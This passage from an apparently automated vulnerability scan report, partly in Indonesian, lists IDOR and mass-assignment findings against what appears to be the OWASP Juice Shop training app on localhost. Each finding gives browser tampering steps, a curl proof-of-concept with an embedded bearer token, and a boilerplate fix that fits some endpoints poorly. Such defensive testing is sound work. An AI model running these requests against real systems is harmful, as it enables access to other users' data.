  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"quantity\": 1, \"id\": 1}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 9: Insecure Direct Object Reference (Horizontal IDOR) on DELETE /api/BasketItems/{id}
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/BasketItems/{id}` (`DELETE`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/BasketItems/{id}
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X DELETE "http://localhost:3000/api/BasketItems/{id}" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"ProductId\": 2, \"BasketId\": 1, \"quantity\": 1}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 10: Insecure Direct Object Reference (Horizontal IDOR) on DELETE /api/Feedbacks/{id}
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Feedbacks/{id}` (`DELETE`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Feedbacks/{id}
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X DELETE "http://localhost:3000/api/Feedbacks/{id}" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"UserId\": 1, \"comment\": \"Nothing useful available here! (***der@juice-sh.op)\", \"rating\": 1}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 11: Insecure Direct Object Reference (Horizontal IDOR) on PUT /api/Addresss/{id}
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Addresss/{id}` (`PUT`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Console' atau 'Network'
4. Kirim request PUT ke endpoint 'http://localhost:3000/api/Addresss/{id}' dengan memanipulasi payload objek milik korban ('user_b')
5. HASIL: Server berhasil mengeksekusi operasi (status HTTP 200) dan data milik korban terdampak!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X PUT "http://localhost:3000/api/Addresss/{id}" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"streetAddress\": \"QA Probe St\", \"city\": \"QA City\", \"id\": 2}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 12: Insecure Direct Object Reference (Horizontal IDOR) on POST /rest/user/data-export
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/rest/user/data-export` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Console' atau 'Network'
4. Kirim request POST ke endpoint 'http://localhost:3000/rest/user/data-export' dengan memanipulasi payload objek milik korban ('user_b')
5. HASIL: Server berhasil mengeksekusi operasi (status HTTP 200) dan data milik korban terdampak!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/rest/user/data-export" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"UserId\": 1}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.UserId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.UserId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 13: Parameter Tampering / Mass-Assignment on POST /rest/web3/walletNFTVerify
* **CWE ID**: `CWE-915: Improperly Controlled Modification of Dynamically-Determined Object Attributes` | **Severity**: `HIGH`
* **Target Path**: `/rest/web3/walletNFTVerify` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (F12) -> tab 'Console'
4. Kirim request POST ke 'http://localhost:3000/rest/web3/walletNFTVerify' dengan menambahkan/mengubah parameter terlindungi 'UserId' ke nilai yang tidak seharusnya diizinkan
5. HASIL: Server MENERIMA dan MENGEMBALIKAN nilai yang dimanipulasi (HTTP 200) — validasi sisi server tidak ada!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/rest/web3/walletNFTVerify" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"UserId\": 3}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.UserId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.UserId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 14: Insecure Direct Object Reference (Horizontal IDOR) on POST /rest/deluxe-membership
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/rest/deluxe-membership` (`POST`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Console' atau 'Network'
4. Kirim request POST ke endpoint 'http://localhost:3000/rest/deluxe-membership' dengan memanipulasi payload objek milik korban ('user_b')
5. HASIL: Server berhasil mengeksekusi operasi (status HTTP 200) dan data milik korban terdampak!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X POST "http://localhost:3000/rest/deluxe-membership" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs" \
  -H "Content-Type: application/json" \
  -d "{\"UserId\": 3, \"deluxeToken\": \"test-deluxe-token\"}"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.UserId });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.UserId, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 15: Insecure Direct Object Reference (Horizontal IDOR) on GET /rest/user/authentication-details
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/rest/user/authentication-details` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('admin')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/rest/user/authentication-details
7. HASIL: Data privat milik 'admin' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/rest/user/authentication-details" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 16: Insecure Direct Object Reference (Horizontal IDOR) on GET /rest/basket/2
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/rest/basket/2` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/rest/basket/2
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/rest/basket/2" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 17: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/BasketItems/2
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/BasketItems/2` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('user_b')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/BasketItems/2
7. HASIL: Data privat milik 'user_b' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/BasketItems/2" \
  -H "Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoyLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiamltQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiJlNTQxY2E3ZWNmNzJiOGQxMjg2NDc0ZmM2MTNlNWU0NSIsInJvbGUiOiJjdXN0b21lciIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHQuc3ZnIiwidG90cFNlY3JldCI6IiIsImlzQWN0aXZlIjp0cnVlLCJjcmVhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJ1cGRhdGVkQXQiOiIyMDI2LTEyLTE2IDA1OjM0OjQzLjgxOSArMDA6MDAiLCJkZWxldGVkQXQiOm51bGx9LCJiaWQiOjIsImlhdCI6MTc5NzM5OTQwMn0.ha2pkT61uJyiFkO_oykw_iODmWRM2dxf_fM0j_KtjVQNlmx6x4jF14kSjtQD0LJYrY_LPa9ilygngXQ0npdW_Z7k7dM6eYBi-IP_UlEpC0wplATtfDgF62wz0NDFCV7g1zBzLmGE83x3Ic8NXWdtsYVWR8f2l9oT4FbVYIt6Ffs"
```

#### 🔒 Rekomendasi Remediasi / Secure Code Fix:
```typescript
// [Saran Perbaikan / Secure Code Remediation — Node.js / Express]
// ❌ KODE RENTAN (Vulnerable):
// const resource = await Database.find({ id: req.params.id });

// ✅ KODE AMAN (Secure Fix):
const currentUserId = req.user.id; // dari token sesi terverifikasi
const resource = await Database.findOne({
  where: { id: req.params.id, userId: currentUserId }
});
if (!resource) {
  return res.status(403).json({ error: "Akses Ditolak: Anda tidak memiliki izin atas objek ini." });
}

```

---
### Finding 18: Insecure Direct Object Reference (Horizontal IDOR) on GET /api/Users
* **CWE ID**: `CWE-639: Authorization Bypass Through User-Controlled Key` | **Severity**: `HIGH`
* **Target Path**: `/api/Users` (`GET`)

#### 🌐 Panduan Verifikasi Manual di Browser (DevTools):
1. Buka browser pada aplikasi web target: http://localhost:3000
2. Login sebagai pengguna sah berhak akses standar: 'user_a'
3. Buka Chrome Developer Tools (tekan tombol F12) -> pilih tab 'Application' (atau 'Storage')
4. Pada menu Local Storage / Session Storage (atau Cookie Jar), cari parameter identifier objek (misal: 'id')
5. Ubah nilai identifier objek milik 'user_a' menjadi identifier milik korban ('admin')
6. Muat ulang halaman (F5) atau akses URL target: http://localhost:3000/api/Users
7. HASIL: Data privat milik 'admin' bocor di layar dengan status HTTP 200!

#### 💻 Perintah Verifikasi cURL:
```bash
curl -i -X GET "http://localhost:3000/api/Users" \
